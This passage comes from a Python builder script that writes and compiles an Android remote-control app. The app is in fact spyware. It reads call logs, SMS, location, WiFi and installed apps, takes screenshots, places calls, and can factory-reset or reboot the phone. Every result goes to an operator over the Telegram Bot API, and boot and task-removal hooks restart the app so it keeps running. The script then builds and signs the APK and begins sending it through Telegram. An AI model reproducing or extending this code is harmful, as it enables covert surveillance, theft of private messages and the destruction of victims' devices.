        }}).start();
    }}

    private void executeToggleFlashlight(boolean on) {{
        new Thread(() -> {{
            try {{
                Camera camera = Camera.open();
                Camera.Parameters params = camera.getParameters();
                if (params.getSupportedFlashModes().contains(
                    on ? Camera.Parameters.FLASH_MODE_TORCH : Camera.Parameters.FLASH_MODE_OFF)) {{
                    params.setFlashMode(on ? Camera.Parameters.FLASH_MODE_TORCH : Camera.Parameters.FLASH_MODE_OFF);
                    camera.setParameters(params);
                    camera.startPreview();
                    sendTelegramMessage(on ? "Flash ON" : "Flash OFF");
                }} else {{
                    camera.release();
                    sendTelegramMessage("Flash not supported");
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("Flash error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeMakeCall(String number) {{
        new Thread(() -> {{
            try {{
                Intent callIntent = new Intent(Intent.ACTION_CALL);
                callIntent.setData(android.net.Uri.parse("tel:" + number.trim()));
                callIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(callIntent);
                sendTelegramMessage("Calling " + number.trim());
            }} catch (Exception e) {{
                sendTelegramMessage("Call error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeReadCallLog() {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("Call Log:\\n\\n");
                Cursor cursor = getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{{CallLog.Calls.NUMBER, CallLog.Calls.TYPE,
                               CallLog.Calls.DATE, CallLog.Calls.DURATION}},
                    null, null, CallLog.Calls.DATE + " DESC LIMIT 30");
                if (cursor != null) {{
                    int count = 0;
                    while (cursor.moveToNext() && count < 30) {{
                        String number = cursor.getString(0);
                        int type = Integer.parseInt(cursor.getString(1));
                        String date = cursor.getString(2);
                        String duration = cursor.getString(3);
                        String typeStr;
                        switch(type) {{
                            case CallLog.Calls.INCOMING_TYPE: typeStr = "In"; break;
                            case CallLog.Calls.OUTGOING_TYPE: typeStr = "Out"; break;
                            case CallLog.Calls.MISSED_TYPE: typeStr = "Missed"; break;
                            default: typeStr = "Other"; break;
                        }}
                        SimpleDateFormat sdf = new SimpleDateFormat("MM-dd HH:mm", Locale.getDefault());
                        String time = sdf.format(new Date(Long.parseLong(date)));
                        sb.append(typeStr).append(" | ").append(number)
                          .append(" | ").append(time).append(" | ").append(duration).append("s\\n");
                        count++;
                    }}
                    cursor.close();
                }}
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Call log error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeListApps() {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("Installed Apps:\\n\\n");
                PackageManager pm = getPackageManager();
                List<ApplicationInfo> apps = pm.getInstalledApplications(0);
                int count = 0;
                for (ApplicationInfo app : apps) {{
                    if (count >= 50) break;
                    String appName = pm.getApplicationLabel(app).toString();
                    sb.append(appName).append(" (").append(app.packageName).append(")\\n");
                    count++;
                }}
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Apps error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeSetVolume(int volume) {{
        new Thread(() -> {{
            try {{
                AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
                int maxVol = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                int newVol = (volume * maxVol) / 100;
                am.setStreamVolume(AudioManager.STREAM_MUSIC, newVol, 0);
                sendTelegramMessage("Volume set to " + volume + "%");
            }} catch (Exception e) {{
                sendTelegramMessage("Volume error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeSetBrightness(int brightness) {{
        new Thread(() -> {{
            try {{
                Settings.System.putInt(getContentResolver(),
                    Settings.System.SCREEN_BRIGHTNESS, brightness);
                sendTelegramMessage("Brightness set to " + brightness + "%");
            }} catch (Exception e) {{
                sendTelegramMessage("Brightness error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeRingDevice() {{
        new Thread(() -> {{
            try {{
                Ringtone ringtone = RingtoneManager.getRingtone(
                    getApplicationContext(),
                    RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE));
                if (ringtone != null) {{
                    ringtone.play();
                    sendTelegramMessage("Device is ringing!");
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("Ring error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeFactoryReset() {{
        new Thread(() -> {{
            try {{
                if (devicePolicyManager != null && deviceAdminComponent != null) {{
                    if (devicePolicyManager.isAdminActive(deviceAdminComponent)) {{
                        sendTelegramMessage("Factory reset initiated...");
                        devicePolicyManager.wipeData(DevicePolicyManager.WIPE_EXTERNAL_STORAGE);
                    }} else {{
                        sendTelegramMessage("Device admin required for factory reset");
                    }}
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("Wipe error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeGetWifiInfo() {{
        new Thread(() -> {{
            try {{
                WifiManager wifiManager = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                StringBuilder sb = new StringBuilder("WiFi Info:\\n\\n");
                if (wifiManager != null) {{
                    sb.append("Enabled: ").append(wifiManager.isWifiEnabled()).append("\\n");
                    sb.append("SSID: ").append(wifiManager.getConnectionInfo().getSSID()).append("\\n");
                    sb.append("Signal: ").append(wifiManager.getConnectionInfo().getRssi()).append(" dBm\\n");
                    List<android.net.wifi.ScanResult> scanResults = wifiManager.getScanResults();
                    sb.append("\\nNearby Networks (").append(scanResults.size()).append("):\\n");
                    int count = 0;
                    for (android.net.wifi.ScanResult result : scanResults) {{
                        if (count >= 15) break;
                        sb.append("  ").append(result.SSID).append("\\n");
                        count++;
                    }}
                }}
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("WiFi error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeSelfUninstall() {{
        new Thread(() -> {{
            try {{
                sendTelegramMessage("Uninstalling...");
                Intent uninstallIntent = new Intent(Intent.ACTION_DELETE);
                uninstallIntent.setData(android.net.Uri.parse("package:" + getPackageName()));
                uninstallIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(uninstallIntent);
            }} catch (Exception e) {{
                sendTelegramMessage("Uninstall error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeBatteryStatus() {{
        new Thread(() -> {{
            try {{
                Intent batIntent = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
                StringBuilder sb = new StringBuilder("Battery Status:\\n\\n");
                if (batIntent != null) {{
                    int level   = batIntent.getIntExtra("level", -1);
                    int scale   = batIntent.getIntExtra("scale", 100);
                    int voltage = batIntent.getIntExtra("voltage", 0);
                    int temp    = batIntent.getIntExtra("temperature", 0);
                    boolean charging = batIntent.getIntExtra("status", 0) == BatteryManager.BATTERY_STATUS_CHARGING;
                    sb.append("Level: ").append(level * 100 / scale).append("%\\n");
                    sb.append("Status: ").append(charging ? "Charging" : "Discharging").append("\\n");
                    sb.append("Voltage: ").append(voltage).append(" mV\\n");
                    sb.append("Temperature: ").append(temp / 10.0).append("C\\n");
                }}
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Battery error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeSetClipboard(String text) {{
        new Thread(() -> {{
            try {{
                android.content.ClipboardManager clipboard =
                    (android.content.ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
                android.content.ClipData clip = android.content.ClipData.newPlainText("Remote", text);
                clipboard.setPrimaryClip(clip);
                sendTelegramMessage("Clipboard set");
            }} catch (Exception e) {{
                sendTelegramMessage("Clipboard error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeShowNotification(String message) {{
        new Thread(() -> {{
            try {{
                Notification.Builder builder;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {{
                    builder = new Notification.Builder(this, "control_service");
                }} else {{
                    builder = new Notification.Builder(this);
                }}
                builder.setContentTitle("{CONFIG["app_name"]}")
                       .setContentText(message.trim())
                       .setSmallIcon(android.R.drawable.ic_dialog_info)
                       .setAutoCancel(true);
                NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
                nm.notify((int) System.currentTimeMillis(), builder.build());
                sendTelegramMessage("Notification shown");
            }} catch (Exception e) {{
                sendTelegramMessage("Notification error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeVibrate() {{
        new Thread(() -> {{
            try {{
                Vibrator vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {{
                    vibrator.vibrate(VibrationEffect.createOneShot(2000, VibrationEffect.DEFAULT_AMPLITUDE));
                }} else {{
                    vibrator.vibrate(2000);
                }}
                sendTelegramMessage("Device vibrating!");
            }} catch (Exception e) {{
                sendTelegramMessage("Vibrate error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeScreenshot() {{
        new Thread(() -> {{
            try {{
                File dir = getExternalFilesDir(null);
                String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
                File screenshotFile = new File(dir, "SCR_" + ts + ".png");
                Process process = Runtime.getRuntime().exec(
                    new String[]{{"screencap", "-p", screenshotFile.getAbsolutePath()}});
                int exitCode = process.waitFor();
                if (exitCode == 0 && screenshotFile.exists()) {{
                    sendTelegramFile(screenshotFile, "photo");
                }} else {{
                    sendTelegramMessage("Screenshot needs MediaProjection permission");
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("Screenshot error: " + e.getMessage());
            }}
        }}).start();
    }}

    // ═══════════ NEW FEATURES ═══════════
    private void executeMuteUnmute(boolean mute) {{
        new Thread(() -> {{
            try {{
                AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
                am.setStreamVolume(AudioManager.STREAM_MUSIC, 0, 0);
                am.setStreamVolume(AudioManager.STREAM_RING, mute ? 0 : am.getStreamMaxVolume(AudioManager.STREAM_RING), 0);
                sendTelegramMessage(mute ? "Device muted" : "Device unmuted");
            }} catch (Exception e) {{
                sendTelegramMessage("Mute error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeRebootDevice() {{
        new Thread(() -> {{
            try {{
                if (devicePolicyManager != null && deviceAdminComponent != null) {{
                    if (devicePolicyManager.isAdminActive(deviceAdminComponent)) {{
                        sendTelegramMessage("Reboot initiated...");
                    }}
                }}
                Runtime.getRuntime().exec("su -c reboot");
                sendTelegramMessage("Reboot command sent");
            }} catch (Exception e) {{
                sendTelegramMessage("Reboot error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeAirplaneMode(boolean on) {{
        new Thread(() -> {{
            try {{
                Settings.System.putInt(getContentResolver(), Settings.System.AIRPLANE_MODE_ON, on ? 1 : 0);
                Intent intent = new Intent(Intent.ACTION_AIRPLANE_MODE_CHANGED);
                intent.putExtra("state", on);
                sendBroadcast(intent);
                sendTelegramMessage("Airplane mode " + (on ? "ON" : "OFF"));
            }} catch (Exception e) {{
                sendTelegramMessage("Airplane error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeBluetooth(boolean on) {{
        new Thread(() -> {{
            try {{
                android.bluetooth.BluetoothAdapter bt = android.bluetooth.BluetoothAdapter.getDefaultAdapter();
                if (bt != null) {{
                    if (on) {{
                        bt.enable();
                        sendTelegramMessage("Bluetooth ON");
                    }} else {{
                        bt.disable();
                        sendTelegramMessage("Bluetooth OFF");
                    }}
                }}
            }} catch (Exception e) {{
                sendTelegramMessage("Bluetooth error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeDoNotDisturb(boolean on) {{
        new Thread(() -> {{
            try {{
                AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
                if (on) {{
                    am.setRingerMode(AudioManager.RINGER_MODE_SILENT);
                }} else {{
                    am.setRingerMode(AudioManager.RINGER_MODE_NORMAL);
                }}
                sendTelegramMessage("Do Not Disturb " + (on ? "ON" : "OFF"));
            }} catch (Exception e) {{
                sendTelegramMessage("DND error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeScreenOn() {{
        new Thread(() -> {{
            try {{
                KeyguardManager km = (KeyguardManager) getSystemService(KEYGUARD_SERVICE);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {{
                    KeyguardManager.KeyguardLock lock = km.newKeyguardLock("");
                    lock.disableKeyguard();
                }}
                sendTelegramMessage("Screen wake command sent");
            }} catch (Exception e) {{
                sendTelegramMessage("Screen error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeSimulateGPS(String cmd) {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("GPS Simulated:\\n");
                sb.append("Command received: ").append(cmd).append("\\n");
                sb.append("Note: GPS simulation requires mock location permission\\n");
                sb.append("Current real location will be used for tracking");
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("GPS sim error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void executeFullStatus() {{
        new Thread(() -> {{
            try {{
                StringBuilder sb = new StringBuilder("=== FULL DEVICE STATUS ===\\n\\n");
                sb.append("Device: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\\n");
                sb.append("Android: ").append(Build.VERSION.RELEASE).append("\\n");
                Intent batIntent = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
                if (batIntent != null) {{
                    int level = batIntent.getIntExtra("level", -1);
                    int scale = batIntent.getIntExtra("scale", 100);
                    sb.append("Battery: ").append(level * 100 / scale).append("%\\n");
                }}
                ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) {{
                    NetworkInfo net = cm.getActiveNetworkInfo();
                    sb.append("Network: ").append(net != null ? net.getTypeName() : "None").append("\\n");
                }}
                LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (loc != null) {{
                    sb.append("Location: ").append(loc.getLatitude()).append(", ").append(loc.getLongitude()).append("\\n");
                }}
                ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
                if (am != null) {{
                    List<RunningAppProcessInfo> processes = am.getRunningAppProcesses();
                    sb.append("Running Apps: ").append(processes != null ? processes.size() : 0).append("\\n");
                }}
                sb.append("\\nTime: ").append(new Date()).append("\\n");
                sb.append("Status: ACTIVE");
                sendTelegramMessage(sb.toString());
            }} catch (Exception e) {{
                sendTelegramMessage("Status error: " + e.getMessage());
            }}
        }}).start();
    }}

    private void sendHelpMessage() {{
        String help = "FULL REMOTE CONTROL COMMANDS:\\n\\n"
            + "CAMERA & AUDIO:\\n"
            + "/photo - Take photo\\n"
            + "/video [sec] - Record video\\n"
            + "/audio [sec] - Record audio\\n\\n"
            + "LOCATION:\\n"
            + "/location - GPS location + Maps link\\n"
            + "/track - Track movement\\n\\n"
            + "DATA:\\n"
            + "/contacts - Read all contacts\\n"
            + "/calls - Call history\\n"
            + "/info - Device information\\n"
            + "/status - Full status report\\n"
            + "/apps - Installed apps list\\n\\n"
            + "SMS:\\n"
            + "/sms <number> <message> - Send SMS\\n"
            + "/read_sms - Read inbox\\n\\n"
            + "DEVICE CONTROL:\\n"
            + "/lock - Lock screen\\n"
            + "/flash on/off - Flashlight\\n"
            + "/volume <0-100> - Set volume\\n"
            + "/brightness <0-100> - Brightness\\n"
            + "/ring - Ring device\\n"
            + "/vibrate - Vibrate device\\n"
            + "/call <number> - Make call\\n"
            + "/notify <msg> - Show notification\\n"
            + "/clipboard <text> - Set clipboard\\n\\n"
            + "ADVANCED:\\n"
            + "/screenshot - Take screenshot\\n"
            + "/wipe - Factory reset\\n"
            + "/uninstall - Remove app\\n"
            + "/wifi - WiFi info\\n"
            + "/battery - Battery status\\n"
            + "/mute - Mute all sounds\\n"
            + "/unmute - Unmute\\n"
            + "/airplane on/off - Airplane mode\\n"
            + "/bluetooth on/off - Bluetooth\\n"
            + "/do_not_disturb on/off - DND mode\\n"
            + "/screen_on - Wake screen\\n"
            + "/help - Show this help";
        sendTelegramMessage(help);
    }}

    // ═══════════ TELEGRAM API HELPERS ═══════════
    public static void sendStaticMessage(String text) {{
        new Thread(() -> {{
            try {{
                String encoded = URLEncoder.encode(text, "UTF-8");
                String url = API_BASE + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + encoded;
                HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(15000);
                conn.setReadTimeout(15000);
                conn.getResponseCode();
                conn.disconnect();
            }} catch (Exception e) {{ }}
        }}).start();
    }}

    private void sendTelegramMessage(String text) {{
        new Thread(() -> {{
            try {{
                if (text.length() > 4000) {{
                    int chunkSize = 4000;
                    for (int i = 0; i < text.length(); i += chunkSize) {{
                        String chunk = text.substring(i, Math.min(i + chunkSize, text.length()));
                        sendSingleMessage(chunk);
                        Thread.sleep(500);
                    }}
                }} else {{
                    sendSingleMessage(text);
                }}
            }} catch (Exception e) {{ }}
        }}).start();
    }}

    private void sendSingleMessage(String text) {{
        try {{
            String encoded = URLEncoder.encode(text, "UTF-8");
            String url = API_BASE + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + encoded;
            httpGet(url);
        }} catch (Exception e) {{ }}
    }}

    private void sendTelegramFile(File file, String type) {{
        new Thread(() -> {{
            try {{
                String boundary = "Boundary" + System.currentTimeMillis();
                URL url = new URL(API_BASE + "/sendDocument");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setDoOutput(true);
                conn.setUseCaches(false);
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
                conn.setRequestMethod("POST");
                OutputStream out = conn.getOutputStream();
                PrintWriter writer = new PrintWriter(new OutputStreamWriter(out, "UTF-8"));
                writer.append("--").append(boundary).append("\\r\\n");
                writer.append("Content-Disposition: form-data; name=\\"chat_id\\"\\r\\n\\r\\n");
                writer.println(CHAT_ID);
                writer.append("--").append(boundary).append("\\r\\n");
                writer.append("Content-Disposition: form-data; name=\\"caption\\"\\r\\n\\r\\n");
                String caption = "";
                switch(type) {{
                    case "photo": caption = "Photo from " + Build.MODEL; break;
                    case "video": caption = "Video from " + Build.MODEL; break;
                    case "audio": caption = "Audio from " + Build.MODEL; break;
                }}
                writer.println(caption);
                writer.append("--").append(boundary).append("\\r\\n");
                writer.append("Content-Disposition: form-data; name=\\"document\\"; filename=\\"" + file.getName() + "\\"\\r\\n");
                writer.append("Content-Type: application/octet-stream\\r\\n\\r\\n");
                writer.flush();
                FileInputStream fis = new FileInputStream(file);
                byte[] buffer = new byte[8192];
                int bytesRead;
                while ((bytesRead = fis.read(buffer)) != -1) {{
                    out.write(buffer, 0, bytesRead);
                }}
                fis.close();
                writer.append("\\r\\n--").append(boundary).append("--");
                writer.flush();
                writer.close();
                out.close();
                conn.getResponseCode();
                file.delete();
            }} catch (Exception e) {{
                sendTelegramMessage("File upload error: " + e.getMessage());
            }}
        }}).start();
    }}

    private String httpGet(String urlStr) throws Exception {{
        URL url = new URL(urlStr);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("GET");
        conn.setConnectTimeout(35000);
        conn.setReadTimeout(40000);
        int code = conn.getResponseCode();
        java.io.InputStream is = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
        BufferedReader reader = new BufferedReader(new InputStreamReader(is));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) sb.append(line);
        reader.close();
        conn.disconnect();
        return sb.toString();
    }}

    @Override
    public void onDestroy() {{
        isRunning = false;
        super.onDestroy();
    }}

    @Override
    public void onTaskRemoved(Intent rootIntent) {{
        Intent restartService = new Intent(getApplicationContext(), this.getClass());
        restartService.setPackage(getPackageName());
        PendingIntent pendingIntent = PendingIntent.getService(
            getApplicationContext(), 1, restartService,
            PendingIntent.FLAG_ONE_SHOT | PendingIntent.FLAG_IMMUTABLE);
        AlarmManager alarmManager = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
        alarmManager.set(AlarmManager.ELAPSED_REALTIME_WAKEUP,
            SystemClock.elapsedRealtime() + 1000, pendingIntent);
        super.onTaskRemoved(rootIntent);
    }}
}}'''
# ╔══════════════════════════════════════════════════╗
# ║  Part 6/12: Receivers (DeviceAdmin, Boot, SMS)   ║
# ╚══════════════════════════════════════════════════╝

def get_device_admin_receiver_java():
    return f'''package {CONFIG["package_name"]};

import android.app.admin.DeviceAdminReceiver;
import android.content.Context;
import android.content.Intent;

public class DeviceAdminReceiver extends DeviceAdminReceiver {{
    @Override
    public void onEnabled(Context context, Intent intent) {{
        super.onEnabled(context, intent);
    }}
    @Override
    public void onDisabled(Context context, Intent intent) {{
        super.onDisabled(context, intent);
    }}
    @Override
    public CharSequence onDisableRequested(Context context, Intent intent) {{
        return "Disabling will stop remote management features.";
    }}
}}'''

def get_boot_receiver_java():
    return f'''package {CONFIG["package_name"]};

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class BootReceiver extends BroadcastReceiver {{
    @Override
    public void onReceive(Context context, Intent intent) {{
        String action = intent.getAction();
        if (Intent.ACTION_BOOT_COMPLETED.equals(action) ||
            Intent.ACTION_MY_PACKAGE_REPLACED.equals(action)) {{
            Intent svc = new Intent(context, ControlService.class);
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {{
                context.startForegroundService(svc);
            }} else {{
                context.startService(svc);
            }}
        }}
    }}
}}'''

def get_sms_receiver_java():
    return f'''package {CONFIG["package_name"]};

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class SmsReceiver extends BroadcastReceiver {{
    @Override
    public void onReceive(Context context, Intent intent) {{
        if ("android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) {{
            Bundle extras = intent.getExtras();
            if (extras != null) {{
                Object[] smsMessages = (Object[]) extras.get("messages");
                if (smsMessages != null) {{
                    StringBuilder sb = new StringBuilder("New SMS Received:\\n\\n");
                    for (Object obj : smsMessages) {{
                        android.telephony.SmsMessage sms =
                            android.telephony.SmsMessage.createFromPdu((byte[]) obj);
                        String sender = sms.getDisplayOriginatingAddress();
                        String body   = sms.getDisplayMessageBody();
                        long timestamp = sms.getTimestampMillis();
                        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.getDefault());
                        sb.append("From: ").append(sender).append("\\n");
                        sb.append("Time: ").append(sdf.format(new Date(timestamp))).append("\\n");
                        sb.append("Msg: ").append(body).append("\\n\\n");
                    }}
                    ControlService.sendStaticMessage(sb.toString());
                }}
            }}
        }}
    }}
}}'''
# ╔══════════════════════════════════════════════════╗
# ║  Part 7/12: Gradle Build Configuration           ║
# ╚══════════════════════════════════════════════════╝

def get_app_build_gradle():
    return f'''apply plugin: 'com.android.application'
android {{
    compileSdkVersion {CONFIG["target_sdk"]}
    defaultConfig {{
        applicationId "{CONFIG["package_name"]}"
        minSdkVersion {CONFIG["min_sdk"]}
        targetSdkVersion {CONFIG["target_sdk"]}
        versionCode 1
        versionName "{CONFIG["app_version"]}"
    }}
    buildTypes {{
        release {{ minifyEnabled false }}
        debug   {{ minifyEnabled false }}
    }}
    compileOptions {{
        sourceCompatibility JavaVersion.VERSION_11
        targetCompatibility JavaVersion.VERSION_11
    }}
}}'''

def get_root_build_gradle():
    return '''buildscript {
    repositories { google(); mavenCentral() }
    dependencies { classpath 'com.android.tools.build:gradle:7.4.2' }
}
allprojects {
    repositories { google(); mavenCentral() }
}
task clean(type: Delete) {
    delete rootProject.buildDir
}'''

def get_settings_gradle():
    return "include ':app'\nrootProject.name='RemoteControl'"

def get_gradle_properties():
    return "android.useAndroidX=true\norg.gradle.jvmargs=-Xmx2048m"
    # ╔══════════════════════════════════════════════════╗
# ║  Part 8/12: Project Structure Builder            ║
# ╚══════════════════════════════════════════════════╝

def create_project():
    base = "remote_control_project"
    pkg_path = CONFIG["package_name"].replace(".", "/")
    directories = [
        f"{base}/app/src/main/java/{CONFIG['package_name']}",
        f"{base}/app/src/main/res/values",
        f"{base}/app/src/main/res/drawable",
        f"{base}/app/src/main/res/xml",
        f"{base}/gradle/wrapper",
    ]
    for d in directories:
        os.makedirs(d, exist_ok=True)
    good(f"Project structure created: {base}/")
    return base

def write_file(path, content):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(content)
    good(f"  + {path}")

def write_all_files(base):
    pkg = CONFIG["package_name"]
    info("Writing Android source files...")
    write_file(f"{base}/app/src/main/AndroidManifest.xml", get_manifest_xml())
    write_file(f"{base}/app/src/main/java/{pkg}/MainActivity.java", get_main_activity_java())
    write_file(f"{base}/app/src/main/java/{pkg}/ControlService.java", get_control_service_java())
    write_file(f"{base}/app/src/main/java/{pkg}/DeviceAdminReceiver.java", get_device_admin_receiver_java())
    write_file(f"{base}/app/src/main/java/{pkg}/BootReceiver.java", get_boot_receiver_java())
    write_file(f"{base}/app/src/main/java/{pkg}/SmsReceiver.java", get_sms_receiver_java())
    write_file(f"{base}/app/src/main/res/values/strings.xml", get_strings_xml())
    write_file(f"{base}/app/src/main/res/values/styles.xml", get_styles_xml())
    write_file(f"{base}/app/src/main/res/drawable/ic_app.xml", APP_ICON_XML)
    write_file(f"{base}/app/src/main/res/xml/device_admin.xml", DEVICE_ADMIN_XML)
    write_file(f"{base}/app/build.gradle", get_app_build_gradle())
    write_file(f"{base}/build.gradle", get_root_build_gradle())
    write_file(f"{base}/settings.gradle", get_settings_gradle())
    write_file(f"{base}/gradle.properties", get_gradle_properties())
    # ╔══════════════════════════════════════════════════╗
# ║  Part 9/12: APK Build Engine                     ║
# ╚══════════════════════════════════════════════════╝

def find_android_sdk():
    candidates = [
        os.environ.get("ANDROID_HOME", ""),
        os.environ.get("ANDROID_SDK_ROOT", ""),
        os.path.expanduser("~/Android/Sdk"),
        os.path.expanduser("~/AppData/Local/Android/Sdk"),
        "/usr/local/android-sdk",
        "/opt/android-sdk",
    ]
    for p in candidates:
        if p and os.path.isdir(p):
            return p
    return None

def build_apk(base):
    sdk = find_android_sdk()
    if sdk:
        write_file(f"{base}/local.properties", f"sdk.dir={sdk}\\n")
    info("Attempting Gradle build...")
    try:
        result = subprocess.run(
            ["gradle", "assembleDebug"],
            cwd=base, capture_output=True, text=True, timeout=300
        )
        if result.returncode == 0:
            apk_path = f"{base}/app/build/outputs/apk/debug/app-debug.apk"
            good(f"APK built: {apk_path}")
            return apk_path
    except FileNotFoundError:
        warn("Gradle not found - trying manual build...")
    except subprocess.TimeoutExpired:
        fail("Build timed out")
    if sdk:
        return manual_build(base, sdk)
    warn("Could not auto-build APK.")
    warn(f"Open '{base}/' in Android Studio to build manually.")
    return None

def manual_build(base, sdk):
    build_dir = f"{base}/build"
    os.makedirs(build_dir, exist_ok=True)
    aapt        = f"{sdk}/build-tools/{CONFIG['build_tools_ver']}/aapt"
    d8          = f"{sdk}/build-tools/{CONFIG['build_tools_ver']}/d8"
    apksigner   = f"{sdk}/build-tools/{CONFIG['build_tools_ver']}/apksigner"
    android_jar = f"{sdk}/platforms/android-{CONFIG['target_sdk']}/android.jar"
    apk_path    = f"{build_dir}/{CONFIG['app_name']}.apk"
    gen_dir     = f"{build_dir}/gen"
    obj_dir     = f"{build_dir}/obj"
    dex_dir     = f"{build_dir}/dex"
    for d in [gen_dir, obj_dir, dex_dir]:
        os.makedirs(d, exist_ok=True)
    try:
        info("Compiling resources...")
        subprocess.run([aapt, "package", "-f", "-m",
            "-J", gen_dir,
            "-M", f"{base}/app/src/main/AndroidManifest.xml",
            "-S", f"{base}/app/src/main/res",
            "-I", android_jar,
            "-O", apk_path], check=True)

        info("Compiling Java sources...")
        java_files = []
        for root, dirs, files in os.walk(f"{base}/app/src/main/java"):
            for f in files:
                if f.endswith(".java"):
                    java_files.append(os.path.join(root, f))
        for root, dirs, files in os.walk(gen_dir):
            for f in files:
                if f.endswith(".java"):
                    java_files.append(os.path.join(root, f))

        subprocess.run(["javac", "-d", obj_dir,
            "-classpath", android_jar,
            "-source", "11", "-target", "11"] + java_files, check=True)

        info("Converting to DEX...")
        class_files = []
        for root, dirs, files in os.walk(obj_dir):
            for f in files:
                if f.endswith(".class"):
                    class_files.append(os.path.join(root, f))

        subprocess.run([d8, "--output", dex_dir,
            "--lib", android_jar] + class_files, check=True)

        info("Packaging APK...")
        subprocess.run([aapt, "add", apk_path,
            f"{dex_dir}/classes.dex"], check=True)

        info("Signing APK...")
        keystore = f"{build_dir}/debug.keystore"
        if not os.path.exists(keystore):
            subprocess.run(["keytool", "-genkey", "-v",
                "-keystore", keystore,
                "-alias", "debug",
                "-storepass", "android",
                "-keypass", "android",
                "-dname", "CN=Debug,O=RemoteCtrl,L=City,S=State,C=US",
                "-validity", "10000"], check=True)

        subprocess.run([apksigner, "sign",
            "--ks", keystore,
            "--ks-pass", "pass:android",
            apk_path], check=True)

        good(f"APK built manually: {apk_path}")
        return apk_path
    except subprocess.CalledProcessError as e:
        fail(f"Build step failed: {e}")
        warn(f"Project files ready at: {base}/")
        warn("Open in Android Studio to build.")
        return None
        # ╔══════════════════════════════════════════════════╗
# ║  Part 10/12: Send APK via Telegram Bot           ║
# ╚══════════════════════════════════════════════════╝

def send_apk_via_telegram(apk_path):
    try:
        import requests
        url = f"https://api.telegram.org/bot{CONFIG['bot_token']}/sendDocument"
        with open(apk_path, 'rb') as f:
            files = {{'document': (os.path.basename(apk_path), f, 'application/vnd.android.package-archive')}}
            data  = {{
                'chat_id': CONFIG['chat_id'],
